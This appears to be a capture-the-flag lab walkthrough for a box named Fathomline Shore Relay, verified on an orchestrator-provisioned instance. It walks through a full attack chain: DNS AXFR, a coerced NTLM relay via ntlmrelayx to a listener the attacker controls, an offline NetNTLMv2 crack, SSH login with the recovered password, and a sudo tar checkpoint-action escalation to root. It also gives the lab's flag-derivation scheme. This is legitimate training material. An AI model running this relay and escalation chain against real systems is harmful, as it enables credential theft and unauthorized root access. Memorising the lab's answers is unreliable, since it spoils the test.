# Fathomline — Shore Relay: live-platform walkthrough

Verified end to end through a real orchestrator-provisioned instance
(Docker backend), attacking entirely from outside the container (no
VM/loopback shortcuts) — a genuine DNS AXFR, a genuine live NTLM
relay (zero-knowledge share read), and a genuine offline NetNTLMv2
crack. No bugs found in the box itself. All 10 flags cross-checked
against `HMAC-SHA256(team_secret, f"{box_id}:{n}")[:10]` wrapped in
`HLC{...}`.

## Attacker-side setup notes (this environment had no sudo/hashcat)

- **`ntlmrelayx.py` needs a real network path from the container back
  to the attacker.** The orchestrator's Docker bridge gateway IP
  (`docker inspect <container> --format '{{json .NetworkSettings.Networks}}'`
  → `.Gateway`, e.g. `10.201.5.1`) is reachable from inside the
  container and routes to a listener bound on the host's `0.0.0.0`.
  Point the ticket's UNC path at `\\<gateway-ip>:<listen-port>\...`.
- **`ntlmrelayx.py` reads stdin to stay alive and exits cleanly
  (code 0) the instant stdin hits EOF** — a background/detached launch
  with stdin from `/dev/null` is an immediate EOF, so the process
  looks like it started fine (logs "Servers started, waiting for
  connections") and then silently vanishes within a second or two.
  Give it a FIFO instead, held open by a dummy `sleep infinity`
  process (`mkfifo stdin.fifo; (exec 9>stdin.fifo; sleep infinity) &`),
  and launch `ntlmrelayx.py ... < stdin.fifo`. This is the same gotcha
  this box's own `vm/scripts/attacker-start-relay.sh` already documents
  for the VM build — it applies identically outside a VM.
- No `smbclient`/`snmpget`/`hashcat` CLI available in this sandbox —
  used the `smbprotocol` Python library directly (low-level
  `Connection`/`Session`/`TreeConnect`/`Open` API, since the high-level
  `smbclient` wrapper doesn't honor a non-445 port against a plain UNC
  path) for every SMB read, and a ~25-line pure-Python NetNTLMv2
  cracker (`MD4` via `pycryptodome`, since this host's OpenSSL has MD4
  disabled) against the 15-word wordlist for the offline crack.

## Full verified chain

```
dig AXFR fathomline.internal @<host> -p <dns_tcp_port>   # Flags 1-3

# SMB guest read of the dropbox share's readme.txt -> Flag 4 + ticket format

# Start a relay listener on your own attacking machine:
mkfifo stdin.fifo
(exec 9>stdin.fifo; sleep infinity) &
ntlmrelayx.py -t smb://<host>:<smb_port> -smb2support -i --no-da --no-dump --no-acl \
    -dh -of capturedhash --smb-port 4455 -ip 0.0.0.0 < stdin.fifo &

# Drop a ticket on the dropbox queue (anonymous SMB write):
#   PATH: \\<your-reachable-address>:4455\x\x
# The File-Check Validator polls every ~4s, connects out, and
# authenticates as FATHOMLINE\svc_filecheck against your listener.

# Flag 5 is unconditional once the validator processes ANY ticket --
# read from the dropbox's processed/confirmation.txt (no relay success needed).

# Flag 6 requires the live relay to actually succeed -- use ntlmrelayx's
# interactive SMB console (TCP port it prints, e.g. 11000) to read
# svc-private\engineering_notes.txt with zero credentials ever learned.

# Offline-crack capturedhash_ntlmv2 against docker/wordlist-mini.txt -> Harbor2024!

ssh svc_filecheck@<host> -p <ssh_port>   # password: Harbor2024!
cat user.txt                              # Flag 7
cat notes.txt                             # Flag 8 + hint toward passwordless sudo on `tar`
# tar GTFOBins checkpoint-action escalation:
echo '#!/bin/sh
cat /var/log/shorerelay_ops.log
cat /root/root.txt' > /tmp/rootcmd.sh && chmod 755 /tmp/rootcmd.sh
sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/tmp/rootcmd.sh   # Flags 9-10
```

All 10 values were cross-checked directly against
`hmac.new(team_secret, f"fathomline-master-shorerelay:{n}", sha256).hexdigest()[:10]`
for n=1..10 and matched exactly.
